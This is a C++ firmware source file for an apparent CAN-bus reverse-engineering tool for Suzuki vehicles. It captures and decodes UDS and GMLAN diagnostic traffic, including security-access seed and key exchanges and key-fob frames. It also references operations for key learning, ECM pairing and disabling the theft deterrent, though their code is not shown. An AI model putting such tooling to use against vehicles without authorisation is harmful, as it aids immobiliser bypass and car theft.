/*
 * SuzukiReverseEngineering.cpp — MOTOR ULTRA-AVANZADO v8.0 "INDUSTRIAL GRADE"
 * ThuleTech HackTools — Professional CAN Reverse Engineering
 * 
 * CONEXIÓN REAL: UDSClient ISO-TP → ECU
 * Descubrimiento, Security, Key Learning, ECM Pairing, BCM Config
 */

#include "SuzukiReverseEngineering.h"
#include "SuzukiTDM.h"
#include <ArduinoJson.h>
#include <LittleFS.h>
#include <cmath>

// ═══════════════════════════════════════════════════════════════════════
//  CONSTRUCTOR / DESTRUCTOR / SETUP
// ═══════════════════════════════════════════════════════════════════════

SuzukiReverseEngineering::SuzukiReverseEngineering(
    SWCANDriver* swcan, SWCANDiagEngine* diag,
    UDSClient* hsUds, UDSClient* swUds, CANDriver* canHW)
    : swcan_(swcan), diag_(diag), hsUds_(hsUds), swUds_(swUds), canHW_(canHW),
      captureActive_(false), capturePaused_(false), captureMode_(CAPTURE_OFF),
      captureCount_(0), captureCapacity_(0), captureDurationMs_(600000),
      realTimeAnalysisEnabled_(true), lastAnalysisMs_(0), lastAnalyzedIdx_(0),
      patternCount_(0), correlationCount_(0), idStatsCount_(0), learnedSeqCount_(0),
      didScanActive_(false), didResultCount_(0),
      discoveredModuleCount_(0), discoveryScanIdx_(0), discoveryPhaseHS_(true),
      lastDiscoveryMs_(0), serviceScanCount_(0), serviceScanIdx_(0),
      eepromDumpActive_(false), eepromBuffer_(nullptr), eepromBytesRead_(0),
      advancedOpState_(OP_IDLE), advancedOpStep_(0), lastResponseTime_(0),
      gmlanDIDScanActive_(false), gmlanDIDScanCurrent_(0), gmlanDIDScanStart_(0),
      gmlanDIDScanEnd_(0), gmlanDIDScanTx_(0x7E0), gmlanDIDScanRx_(0x7E8),
      lastGMLANDIDScanMs_(0), gmlanDIDResultCount_(0) {
    
    memset(&securityState_, 0, sizeof(securityState_));
    memset(discoveredModules_, 0, sizeof(discoveredModules_));
    memset(serviceScanResults_, 0, sizeof(serviceScanResults_));
    memset(advancedOpStatus_, 0, sizeof(advancedOpStatus_));
    allocateCaptureBuffer();
}

SuzukiReverseEngineering::~SuzukiReverseEngineering() {
    deallocateCaptureBuffer();
    if (eepromBuffer_) free(eepromBuffer_);
}

void SuzukiReverseEngineering::allocateCaptureBuffer() {
#ifdef CONFIG_SPIRAM
    capturedFrames_    = (RevEngFrame*)ps_malloc(MAX_CAPTURE_FRAMES * sizeof(RevEngFrame));
    detectedPatterns_  = (DetectedPattern*)ps_malloc(MAX_PATTERNS_DETECTED * sizeof(DetectedPattern));
    correlations_      = (RequestResponsePair*)ps_malloc(MAX_CORRELATIONS * sizeof(RequestResponsePair));
    idStats_           = (IDStatistics*)ps_malloc(MAX_UNIQUE_IDS * sizeof(IDStatistics));
    learnedSequences_  = (LearnedSequence*)ps_malloc(MAX_SEQUENCES_LEARNED * sizeof(LearnedSequence));
    didResults_        = (DIDResult*)ps_malloc(MAX_DID_RESULTS * sizeof(DIDResult));
#else
    capturedFrames_    = (RevEngFrame*)malloc(MAX_CAPTURE_FRAMES * sizeof(RevEngFrame));
    detectedPatterns_  = (DetectedPattern*)malloc(MAX_PATTERNS_DETECTED * sizeof(DetectedPattern));
    correlations_      = (RequestResponsePair*)malloc(MAX_CORRELATIONS * sizeof(RequestResponsePair));
    idStats_           = (IDStatistics*)malloc(MAX_UNIQUE_IDS * sizeof(IDStatistics));
    learnedSequences_  = (LearnedSequence*)malloc(MAX_SEQUENCES_LEARNED * sizeof(LearnedSequence));
    didResults_        = (DIDResult*)malloc(MAX_DID_RESULTS * sizeof(DIDResult));
#endif
    if (capturedFrames_) {
        captureCapacity_ = MAX_CAPTURE_FRAMES;
        memset(capturedFrames_, 0, MAX_CAPTURE_FRAMES * sizeof(RevEngFrame));
    } else {
        captureCapacity_ = 0;
        Serial.println("[REVENG] PSRAM allocation FAILED!");
    }
    if (detectedPatterns_)  memset(detectedPatterns_, 0, MAX_PATTERNS_DETECTED * sizeof(DetectedPattern));
    if (correlations_)      memset(correlations_, 0, MAX_CORRELATIONS * sizeof(RequestResponsePair));
    if (idStats_)           memset(idStats_, 0, MAX_UNIQUE_IDS * sizeof(IDStatistics));
    if (learnedSequences_)  memset(learnedSequences_, 0, MAX_SEQUENCES_LEARNED * sizeof(LearnedSequence));
    if (didResults_)        memset(didResults_, 0, MAX_DID_RESULTS * sizeof(DIDResult));
}

void SuzukiReverseEngineering::deallocateCaptureBuffer() {
    if (capturedFrames_)   free(capturedFrames_);
    if (detectedPatterns_) free(detectedPatterns_);
    if (correlations_)     free(correlations_);
    if (idStats_)          free(idStats_);
    if (learnedSequences_) free(learnedSequences_);
    if (didResults_)       free(didResults_);
}

void SuzukiReverseEngineering::begin() {
    Serial.println("[REVENG] ══════════════════════════════════════════");
    Serial.println("[REVENG]  v8.1 INDUSTRIAL GRADE + GMLAN ENGINE");
    Serial.println("[REVENG]  CANHS: UDS ISO 14229 (500k)");
    Serial.println("[REVENG]  SWCAN: GMLAN Protocol (33.3k)");
    Serial.println("[REVENG] ══════════════════════════════════════════");
    Serial.printf("[REVENG]   Buffer: %u frames (%.1f MB)\n",
                  captureCapacity_, (captureCapacity_ * sizeof(RevEngFrame)) / 1048576.0f);
    Serial.printf("[REVENG]   CANHS UDS: %s\n", hsUds_ ? "CONNECTED" : "N/A");
    Serial.printf("[REVENG]   SWCAN GMLAN: %s\n", swUds_ ? "CONNECTED" : "N/A");
    Serial.printf("[REVENG]   CAN HW:    %s\n", canHW_ ? "CONNECTED" : "N/A");
    Serial.printf("[REVENG]   UDS DIDs: %u | GMLAN DIDs: %u | CAN Matrix: %u\n",
                  KNOWN_DID_COUNT, GMLAN_DID_COUNT, CAN_MATRIX_COUNT);
    Serial.printf("[REVENG]   UDS Services: %u | GMLAN Services: %u\n",
                  SCAN_SERVICES_UDS_COUNT, SCAN_SERVICES_GMLAN_COUNT);
    Serial.println("[REVENG]   Real-Time Analysis: ON");
    Serial.println("[REVENG] ══════════════════════════════════════════");
}

void SuzukiReverseEngineering::feedWatchdog() {
    vTaskDelay(1);
}

// ═══════════════════════════════════════════════════════════════════════
//  UPDATE — MÁQUINA DE ESTADOS NO-BLOQUEANTE
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::update() {
    uint32_t now = millis();

    // DID scanner progresivo
    if (didScanActive_ && (now - lastDIDScanMs_ >= 200)) {
        if (didScanCurrent_ <= didScanEnd_ && didResultCount_ < MAX_DID_RESULTS) {
            DIDResult result;
            if (readDID(didScanCurrent_, result, didScanUseCANHS_)) {
                if (result.success) {
                    didResults_[didResultCount_++] = result;
                    Serial.printf("[REVENG] DID 0x%04X found: %u bytes\n", didScanCurrent_, result.length);
                }
            }
            didScanCurrent_++;
            lastDIDScanMs_ = now;
            if (didScanCurrent_ % 10 == 0) sendTesterPresent(didScanUseCANHS_);
        } else {
            didScanActive_ = false;
            Serial.printf("[REVENG] DID scan complete: %u found\n", didResultCount_);
        }
        feedWatchdog();
    }

    // GMLAN DID scanner (SWCAN)
    if (gmlanDIDScanActive_) {
        updateGMLANDIDScan();
    }

    // Análisis en tiempo real
    if (captureActive_ && !capturePaused_ && realTimeAnalysisEnabled_) {
        if (now - lastAnalysisMs_ >= ANALYSIS_INTERVAL_MS) {
            if (lastAnalyzedIdx_ < captureCount_) {
                uint16_t end_idx = (captureCount_ < lastAnalyzedIdx_ + CAPTURE_CHUNK_SIZE)
                                   ? captureCount_ : lastAnalyzedIdx_ + CAPTURE_CHUNK_SIZE;
                analyzeChunk(lastAnalyzedIdx_, end_idx);
                lastAnalyzedIdx_ = end_idx;
            }
            lastAnalysisMs_ = now;
            feedWatchdog();
        }
    }

    // Máquina de estados para operaciones avanzadas
    switch (advancedOpState_) {
        case OP_MODULE_SCAN:    updateModuleDiscovery(); break;
        case OP_SERVICE_SCAN:   updateServiceScan();     break;
        case OP_KEY_LEARNING:   updateKeyLearning();     break;
        case OP_ECM_PAIRING:    updateECMPairing();      break;
        case OP_BCM_CONFIG:     updateBCMConfig();       break;
        case OP_EEPROM_DUMP:    updateEEPROMDump();      break;
        case OP_ROM_EXTRACT:    updateROMExtraction();   break;
        case OP_VTD_LEARN:      updateVTDLearn();        break;
        case OP_VTD_DISABLE:   updateVTDDisableScan();  break;
        case OP_VTD_REINSERT:  updateVTDReinsert();     break;
        case OP_IMMO_ANALYZER: updateImmoAnalyzer();    break;
        default: break;
    }
}

// ═══════════════════════════════════════════════════════════════════════
//  CAPTURA INTELIGENTE
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::startCapture(CaptureMode mode, uint32_t duration_sec) {
    if (!capturedFrames_) { Serial.println("[REVENG] Buffer not allocated!"); return; }
    captureActive_ = true;
    capturePaused_ = false;
    captureMode_ = mode;
    captureCount_ = 0;
    captureStartMs_ = millis();
    captureDurationMs_ = duration_sec * 1000;
    lastAnalyzedIdx_ = 0;
    patternCount_ = 0;
    correlationCount_ = 0;
    idStatsCount_ = 0;
    const char* modes[] = {"OFF","SWCAN","CANHS","BOTH","UDS","INTELLIGENT"};
    Serial.printf("[REVENG] Capture started — Mode: %s, Duration: %us\n", modes[mode], duration_sec);
}

void SuzukiReverseEngineering::stopCapture() {
    if (!captureActive_) return;
    captureActive_ = false;
    uint32_t duration = millis() - captureStartMs_;
    Serial.printf("[REVENG] Capture stopped — %u frames in %lu ms\n", captureCount_, duration);
    if (captureCount_ > 0) {
        Serial.println("[REVENG] Running full analysis...");
        analyzeNow();
        Serial.printf("[REVENG] Analysis: %u patterns, %u correlations, %u unique IDs\n",
                      patternCount_, correlationCount_, idStatsCount_);
    }
}

void SuzukiReverseEngineering::pauseCapture()  { if (captureActive_) { capturePaused_ = true;  Serial.println("[REVENG] Paused"); } }
void SuzukiReverseEngineering::resumeCapture() { if (captureActive_ && capturePaused_) { capturePaused_ = false; Serial.println("[REVENG] Resumed"); } }

float SuzukiReverseEngineering::getCaptureProgress() const {
    if (!captureActive_ || captureDurationMs_ == 0) return 0.0f;
    return (float)(millis() - captureStartMs_) / (float)captureDurationMs_;
}

void SuzukiReverseEngineering::clearCapture() {
    captureCount_ = 0; patternCount_ = 0; correlationCount_ = 0; idStatsCount_ = 0; lastAnalyzedIdx_ = 0;
    Serial.println("[REVENG] Capture cleared");
}

// ═══════════════════════════════════════════════════════════════════════
//  FRAME INGESTION — onSWCANFrame / onCANHSFrame
// ═══════════════════════════════════════════════════════════════════════

static void initFrameFields(RevEngFrame& f) {
    f.category = CAT_UNKNOWN;
    f.is_uds = false;
    f.uds_service = 0;
    f.uds_subfunction = 0;
    f.is_positive_response = false;
    f.nrc_code = 0;
    f.correlated_idx = -1;
    f.response_time_ms = 0;
    f.repeat_count = 0;
    f.entropy = 0.0f;
    f.pattern_id = 0;
    memset(f.decoded, 0, sizeof(f.decoded));
    memset(f.notes, 0, sizeof(f.notes));
}

void SuzukiReverseEngineering::onSWCANFrame(uint32_t id, const uint8_t* data, uint8_t dlc) {
    if (!captureActive_ || capturePaused_) return;
    if (captureMode_ == CAPTURE_CANHS_ONLY) return;
    if (captureCount_ >= captureCapacity_) return;

    RevEngFrame& f = capturedFrames_[captureCount_];
    f.timestamp_ms = millis() - captureStartMs_;
    f.id = id; f.dlc = dlc;
    memcpy(f.data, data, dlc);
    f.is_swcan = true;
    initFrameFields(f);

    // SIEMPRE clasificar — no solo en modo INTELLIGENT
    classifyFrame(f);
    f.entropy = calculateEntropy(f.data, f.dlc);
    matchCANMatrix(f);

    if (captureMode_ == CAPTURE_UDS_ONLY && !f.is_uds) return;
    captureCount_++;
}

void SuzukiReverseEngineering::onCANHSFrame(uint32_t id, const uint8_t* data, uint8_t dlc) {
    if (!captureActive_ || capturePaused_) return;
    if (captureMode_ == CAPTURE_SWCAN_ONLY) return;
    if (captureCount_ >= captureCapacity_) return;

    RevEngFrame& f = capturedFrames_[captureCount_];
    f.timestamp_ms = millis() - captureStartMs_;
    f.id = id; f.dlc = dlc;
    memcpy(f.data, data, dlc);
    f.is_swcan = false;
    initFrameFields(f);

    // SIEMPRE clasificar
    classifyFrame(f);
    f.entropy = calculateEntropy(f.data, f.dlc);
    matchCANMatrix(f);

    if (captureMode_ == CAPTURE_UDS_ONLY && !f.is_uds) return;
    captureCount_++;
}

// ═══════════════════════════════════════════════════════════════════════
//  CLASIFICACIÓN Y DECODIFICACIÓN
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::classifyFrame(RevEngFrame& f) {
    // SWCAN frames → check GMLAN first, then UDS fallback
    if (f.is_swcan) {
        // Extended 29-bit GMLAN IDs (module periodic broadcasts)
        if (f.id > 0x7FF) {
            f.category = CAT_PERIODIC_HEARTBEAT;
            // Lookup in GMLAN extended ID table
            for (uint8_t i = 0; i < GMLAN_EXT_ID_COUNT; i++) {
                if (GMLAN_EXT_IDS[i].can_id == f.id) {
                    snprintf(f.decoded, sizeof(f.decoded), "GMLAN %s: %s",
                             GMLAN_EXT_IDS[i].module, GMLAN_EXT_IDS[i].description);
                    return;
                }
            }
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN EXT 0x%08lX", (unsigned long)f.id);
            return;
        }
        if (isGMLANFrame(f.id, f.data, f.dlc)) {
            f.is_uds = true;  // Mark as diagnostic
            decodeGMLANFrame(f);
            return;
        }
    }
    // CANHS or non-GMLAN SWCAN → standard UDS check
    if (isUDSFrame(f.id, f.data, f.dlc)) {
        f.is_uds = true;
        decodeUDSFrame(f);
        return;
    }
    // TDM patterns
    if (f.id == 0x621 || f.id == 0x629) {
        f.category = CAT_TDM_PRESENCE;
        snprintf(f.decoded, sizeof(f.decoded), "TDM Presence [%02X %02X %02X %02X]",
                 f.data[0], f.data[1], f.data[2], f.data[3]);
        return;
    }
    if (f.id == 0x641 || f.id == 0x649) {
        f.category = CAT_TDM_KEYFOB;
        snprintf(f.decoded, sizeof(f.decoded), "TDM KeyFob [%02X %02X %02X %02X %02X %02X %02X %02X]",
                 f.data[0], f.data[1], f.data[2], f.data[3],
                 f.data[4], f.data[5], f.data[6], f.data[7]);
        return;
    }
    // Entropy check
    if (f.entropy > ENTROPY_THRESHOLD) {
        f.category = CAT_ENCRYPTED_DATA;
        snprintf(f.notes, sizeof(f.notes), "High entropy %.2f", f.entropy);
        return;
    }
    f.category = CAT_PERIODIC_HEARTBEAT;
}

bool SuzukiReverseEngineering::isUDSFrame(uint32_t id, const uint8_t* data, uint8_t dlc) {
    // Standard OBD-II / UDS ID ranges
    if ((id >= 0x7E0 && id <= 0x7EF) || (id >= 0x7F0 && id <= 0x7FF)) return true;
    // Extended GM: 0x241-0x24F → 0x641-0x64F
    if ((id >= 0x241 && id <= 0x24F) || (id >= 0x641 && id <= 0x64F)) return true;
    // Check first byte for known UDS services
    if (dlc >= 2) {
        uint8_t sid = data[0];
        if (sid == 0x7F) return true; // Negative response
        if ((sid & 0x40) && (sid != 0x40)) return true; // Positive response
        if (sid >= 0x10 && sid <= 0x3E) return true;
    }
    return false;
}

void SuzukiReverseEngineering::decodeUDSFrame(RevEngFrame& f) {
    uint8_t sid = f.data[0];
    
    if (sid == 0x7F) {
        // Negative response
        f.category = CAT_UDS_NEGATIVE_RESPONSE;
        f.is_positive_response = false;
        f.nrc_code = (f.dlc >= 3) ? f.data[2] : 0;
        f.uds_service = (f.dlc >= 2) ? f.data[1] : 0;
        snprintf(f.decoded, sizeof(f.decoded), "NRC 0x%02X for SID 0x%02X: %s",
                 f.nrc_code, f.uds_service, nrcToString(f.nrc_code));
        return;
    }
    
    if (sid & 0x40) {
        // Positive response
        f.is_positive_response = true;
        f.uds_service = sid & 0x3F;
        f.uds_subfunction = (f.dlc >= 2) ? f.data[1] : 0;
        f.category = CAT_UDS_RESPONSE;
        snprintf(f.decoded, sizeof(f.decoded), "+Response SID 0x%02X: %s",
                 f.uds_service, serviceToString(f.uds_service));
        return;
    }

    // Request
    f.uds_service = sid;
    f.uds_subfunction = (f.dlc >= 2) ? f.data[1] : 0;

    switch (sid) {
        case 0x10:
            f.category = CAT_SESSION_CONTROL;
            snprintf(f.decoded, sizeof(f.decoded), "DiagSession 0x%02X", f.uds_subfunction);
            break;
        case 0x27:
            f.category = (f.uds_subfunction & 1) ? CAT_SECURITY_SEED : CAT_SECURITY_KEY;
            snprintf(f.decoded, sizeof(f.decoded), "SecAccess Level %u %s",
                     f.uds_subfunction, (f.uds_subfunction & 1) ? "RequestSeed" : "SendKey");
            break;
        case 0x22:
            f.category = CAT_UDS_REQUEST;
            if (f.dlc >= 3) {
                uint16_t did = (f.data[1] << 8) | f.data[2];
                snprintf(f.decoded, sizeof(f.decoded), "ReadDID 0x%04X: %s", did, didToString(did));
            }
            break;
        case 0x2E:
            f.category = CAT_DATA_TRANSFER;
            if (f.dlc >= 3) {
                uint16_t did = (f.data[1] << 8) | f.data[2];
                snprintf(f.decoded, sizeof(f.decoded), "WriteDID 0x%04X: %s", did, didToString(did));
            }
            break;
        case 0x23:
            f.category = CAT_MEMORY_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "ReadMemory");
            break;
        case 0x3D:
            f.category = CAT_MEMORY_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "WriteMemory");
            break;
        case 0x14:
            f.category = CAT_DTC_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "ClearDTC");
            break;
        case 0x19:
            f.category = CAT_DTC_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "ReadDTC sub=0x%02X", f.uds_subfunction);
            break;
        case 0x31:
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "RoutineCtrl sub=0x%02X", f.uds_subfunction);
            break;
        default:
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "UDS SID 0x%02X: %s", sid, serviceToString(sid));
            break;
    }
}

void SuzukiReverseEngineering::matchCANMatrix(RevEngFrame& f) {
    for (uint8_t i = 0; i < CAN_MATRIX_COUNT; i++) {
        if (CAN_MATRIX[i].can_id == f.id && CAN_MATRIX[i].is_swcan == f.is_swcan) {
            if (f.category == CAT_PERIODIC_HEARTBEAT || f.category == CAT_UNKNOWN) {
                snprintf(f.decoded, sizeof(f.decoded), "%s", CAN_MATRIX[i].name);
                // Decode value if possible
                if (CAN_MATRIX[i].length_bits <= 16 && f.dlc >= 2) {
                    uint16_t raw = (f.data[CAN_MATRIX[i].start_bit / 8] << 8) | 
                                    f.data[(CAN_MATRIX[i].start_bit / 8) + 1];
                    float val = raw * CAN_MATRIX[i].factor + CAN_MATRIX[i].offset;
                    snprintf(f.notes, sizeof(f.notes), "%.1f %s", val, CAN_MATRIX[i].unit);
                }
            }
            return;
        }
    }
}

float SuzukiReverseEngineering::calculateEntropy(const uint8_t* data, uint8_t length) {
    if (length == 0) return 0.0f;
    uint16_t freq[256] = {0};
    for (uint8_t i = 0; i < length; i++) freq[data[i]]++;
    float entropy = 0.0f;
    for (int i = 0; i < 256; i++) {
        if (freq[i] == 0) continue;
        float p = (float)freq[i] / length;
        entropy -= p * log2f(p);
    }
    return entropy;
}

// ═══════════════════════════════════════════════════════════════════════
//  GMLAN FRAME CLASSIFICATION (SWCAN protocol detection)
// ═══════════════════════════════════════════════════════════════════════

bool SuzukiReverseEngineering::isGMLANFrame(uint32_t id, const uint8_t* data, uint8_t dlc) {
    // GMLAN standard diagnostic IDs (same range as UDS but different protocol)
    if ((id >= 0x7E0 && id <= 0x7EF) || (id >= 0x7F0 && id <= 0x7FF)) return true;
    // GM extended: 0x241-0x24F, 0x541-0x54F, 0x641-0x64F
    if ((id >= 0x241 && id <= 0x24F) || (id >= 0x541 && id <= 0x54F) ||
        (id >= 0x641 && id <= 0x64F)) return true;
    // USDT addresses (GM Unified Diagnostic Transport)
    if (id >= 0x600 && id <= 0x6FF) return true;
    // Check for GMLAN-specific SIDs
    if (dlc >= 1) {
        uint8_t sid = data[0];
        if (sid == 0x7F) return true;  // Negative response
        if (sid == GMLAN_SID_READ_DID_BY_ID || sid == GMLAN_SID_WRITE_DID) return true;
        if (sid == GMLAN_SID_INITIATE_DIAG_OP || sid == GMLAN_SID_RETURN_TO_NORMAL) return true;
        if (sid == GMLAN_SID_REPORT_PROG_STATE || sid == GMLAN_SID_PROGRAMMING_MODE) return true;
        if (sid == GMLAN_SID_READ_DIAG_INFO || sid == GMLAN_SID_READ_DATA_BY_PKT_ID) return true;
        if (sid == GMLAN_SID_DEVICE_CONTROL) return true;
        // Positive responses for GMLAN-specific SIDs
        if (sid == 0x5A || sid == 0x7B || sid == 0x50 || sid == 0x60) return true;
        if (sid == 0xE2 || sid == 0xE5 || sid == 0xE9 || sid == 0xEA || sid == 0xEE) return true;
    }
    return false;
}

void SuzukiReverseEngineering::decodeGMLANFrame(RevEngFrame& f) {
    uint8_t sid = f.data[0];
    
    // Negative response (same as UDS)
    if (sid == 0x7F) {
        f.category = CAT_UDS_NEGATIVE_RESPONSE;
        f.is_positive_response = false;
        f.nrc_code = (f.dlc >= 3) ? f.data[2] : 0;
        f.uds_service = (f.dlc >= 2) ? f.data[1] : 0;
        snprintf(f.decoded, sizeof(f.decoded), "GMLAN NRC 0x%02X for SID 0x%02X: %s",
                 f.nrc_code, f.uds_service, gmlanNrcToString(f.nrc_code));
        return;
    }
    
    // Positive response (SID + 0x40)
    if (sid & 0x40) {
        f.is_positive_response = true;
        uint8_t origSid = sid - 0x40;
        f.uds_service = origSid;
        f.category = CAT_UDS_RESPONSE;
        
        switch (origSid) {
            case GMLAN_SID_READ_DID_BY_ID:  // 0x1A → 0x5A
                if (f.dlc >= 2) {
                    snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ReadDID 0x%02X: %s",
                             f.data[1], gmlanDidToString(f.data[1]));
                } else {
                    snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ReadDID");
                }
                break;
            case GMLAN_SID_WRITE_DID:  // 0x3B → 0x7B
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +WriteDID 0x%02X",
                         (f.dlc >= 2) ? f.data[1] : 0);
                break;
            case GMLAN_SID_INITIATE_DIAG_OP:  // 0x10 → 0x50
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +InitDiagOp");
                break;
            case GMLAN_SID_RETURN_TO_NORMAL:  // 0x20 → 0x60
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ReturnToNormal");
                break;
            case GMLAN_SID_REPORT_PROG_STATE:  // 0xA2 → 0xE2
                if (f.dlc >= 2) {
                    snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ProgState=0x%02X (%s)",
                             f.data[1], gmlanProgStateToString(f.data[1]));
                }
                break;
            case GMLAN_SID_PROGRAMMING_MODE:  // 0xA5 → 0xE5
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ProgrammingMode");
                break;
            case GMLAN_SID_READ_DIAG_INFO:  // 0xA9 → 0xE9
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +ReadDiagInfo");
                break;
            case GMLAN_SID_DEVICE_CONTROL:  // 0xAE → 0xEE
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +DeviceControl");
                break;
            default:
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN +Response SID 0x%02X: %s",
                         origSid, gmlanServiceToString(origSid));
                break;
        }
        return;
    }
    
    // Request
    f.uds_service = sid;
    f.uds_subfunction = (f.dlc >= 2) ? f.data[1] : 0;
    
    switch (sid) {
        case GMLAN_SID_INITIATE_DIAG_OP:  // 0x10
            f.category = CAT_SESSION_CONTROL;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN InitDiagOp sub=0x%02X%s",
                     f.uds_subfunction,
                     f.uds_subfunction == 0x02 ? " (DisableDTCs)" :
                     f.uds_subfunction == 0x03 ? " (EnableDTCs)" :
                     f.uds_subfunction == 0x04 ? " (WakeUpLinks)" : "");
            break;
        case GMLAN_SID_RETURN_TO_NORMAL:  // 0x20
            f.category = CAT_SESSION_CONTROL;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReturnToNormal");
            break;
        case GMLAN_SID_READ_DID_BY_ID:  // 0x1A
            f.category = CAT_UDS_REQUEST;
            if (f.dlc >= 2) {
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReadDID 0x%02X: %s",
                         f.data[1], gmlanDidToString(f.data[1]));
            }
            break;
        case GMLAN_SID_WRITE_DID:  // 0x3B
            f.category = CAT_DATA_TRANSFER;
            if (f.dlc >= 2) {
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN WriteDID 0x%02X: %s",
                         f.data[1], gmlanDidToString(f.data[1]));
            }
            break;
        case GMLAN_SID_SECURITY_ACCESS:  // 0x27
            f.category = (f.uds_subfunction & 1) ? CAT_SECURITY_SEED : CAT_SECURITY_KEY;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN SecAccess 0x%02X %s (2-byte key)",
                     f.uds_subfunction, (f.uds_subfunction & 1) ? "Seed" : "Key");
            break;
        case GMLAN_SID_DISABLE_NORMAL_COMM:  // 0x28
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN DisableNormalComm");
            break;
        case GMLAN_SID_REPORT_PROG_STATE:  // 0xA2
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReportProgrammingState");
            break;
        case GMLAN_SID_PROGRAMMING_MODE:  // 0xA5
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ProgrammingMode sub=0x%02X%s",
                     f.uds_subfunction,
                     f.uds_subfunction == 0x01 ? " (RequestMode)" :
                     f.uds_subfunction == 0x02 ? " (EnableMode)" :
                     f.uds_subfunction == 0x03 ? " (CompleteAndCompatible)" : "");
            break;
        case GMLAN_SID_READ_DIAG_INFO:  // 0xA9
            f.category = CAT_DTC_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReadDiagInfo sub=0x%02X", f.uds_subfunction);
            break;
        case GMLAN_SID_READ_DATA_BY_PKT_ID:  // 0xAA
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReadByPacketId sub=0x%02X", f.uds_subfunction);
            break;
        case GMLAN_SID_DEVICE_CONTROL:  // 0xAE
            f.category = CAT_UDS_REQUEST;
            if (f.dlc >= 3) {
                uint16_t cpid = (f.data[1] << 8) | f.data[2];
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN DeviceControl CPID=0x%04X", cpid);
            } else {
                snprintf(f.decoded, sizeof(f.decoded), "GMLAN DeviceControl");
            }
            break;
        case GMLAN_SID_CLEAR_DTC:  // 0x04
            f.category = CAT_DTC_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ClearDTC");
            break;
        case GMLAN_SID_TESTER_PRESENT:  // 0x3E
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN TesterPresent");
            break;
        case GMLAN_SID_READ_MEMORY:  // 0x23
            f.category = CAT_MEMORY_OPERATION;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN ReadMemByAddr");
            break;
        default:
            f.category = CAT_UDS_REQUEST;
            snprintf(f.decoded, sizeof(f.decoded), "GMLAN SID 0x%02X: %s", sid, gmlanServiceToString(sid));
            break;
    }
}

// ═══════════════════════════════════════════════════════════════════════
//  MOTOR DE ANÁLISIS COMPLETO
// ═══════════════════════════════════════════════════════════════════════

void SuzukiReverseEngineering::analyzeNow() {
    if (captureCount_ == 0) return;
    Serial.printf("[REVENG] Analyzing %u frames...\n", captureCount_);
    categorizeFrames();
    calculateIDStatistics();
    detectRequestResponsePairs();
    detectPeriodicFrames();
    detectPatterns();
    Serial.printf("[REVENG] Analysis complete: %u patterns, %u corr, %u IDs, %u seq\n",
                  patternCount_, correlationCount_, idStatsCount_, learnedSeqCount_);
}

void SuzukiReverseEngineering::enableRealTimeAnalysis(bool enable) {
    realTimeAnalysisEnabled_ = enable;
    Serial.printf("[REVENG] Real-time analysis: %s\n", enable ? "ON" : "OFF");
}

void SuzukiReverseEngineering::analyzeChunk(uint16_t start_idx, uint16_t end_idx) {
    for (uint16_t i = start_idx; i < end_idx && i < captureCount_; i++) {
        RevEngFrame& f = capturedFrames_[i];
        if (f.category == CAT_UNKNOWN) classifyFrame(f);
        // Try to correlate with recent frames
        if (f.is_uds && !f.is_positive_response && f.category == CAT_UDS_REQUEST) {
            uint16_t resp_idx;
            if (correlateRequestResponse(i, resp_idx)) {
                f.correlated_idx = resp_idx;
            }
        }
        // Update ID statistics incrementally
        bool found = false;
        for (uint8_t s = 0; s < idStatsCount_; s++) {
            if (idStats_[s].can_id == f.id && idStats_[s].is_swcan == f.is_swcan) {
                idStats_[s].frame_count++;
                idStats_[s].last_seen_ms = f.timestamp_ms;
                found = true;
                break;
            }
        }
        if (!found && idStatsCount_ < MAX_UNIQUE_IDS) {
            IDStatistics& st = idStats_[idStatsCount_++];
            st.can_id = f.id;
            st.frame_count = 1;
            st.first_seen_ms = f.timestamp_ms;
            st.last_seen_ms = f.timestamp_ms;
            st.is_swcan = f.is_swcan;
            st.primary_category = f.category;
            st.signal_name = nullptr;
            // Match CAN matrix
            for (uint8_t m = 0; m < CAN_MATRIX_COUNT; m++) {
                if (CAN_MATRIX[m].can_id == f.id && CAN_MATRIX[m].is_swcan == f.is_swcan) {
                    st.signal_name = CAN_MATRIX[m].name;
                    st.is_periodic = true;
                    st.period_ms = CAN_MATRIX[m].cycle_ms;
                    break;
                }
            }
        }
    }
}

void SuzukiReverseEngineering::categorizeFrames() {
    for (uint16_t i = 0; i < captureCount_; i++) {
        if (capturedFrames_[i].category == CAT_UNKNOWN) {
            classifyFrame(capturedFrames_[i]);
        }
    }
}

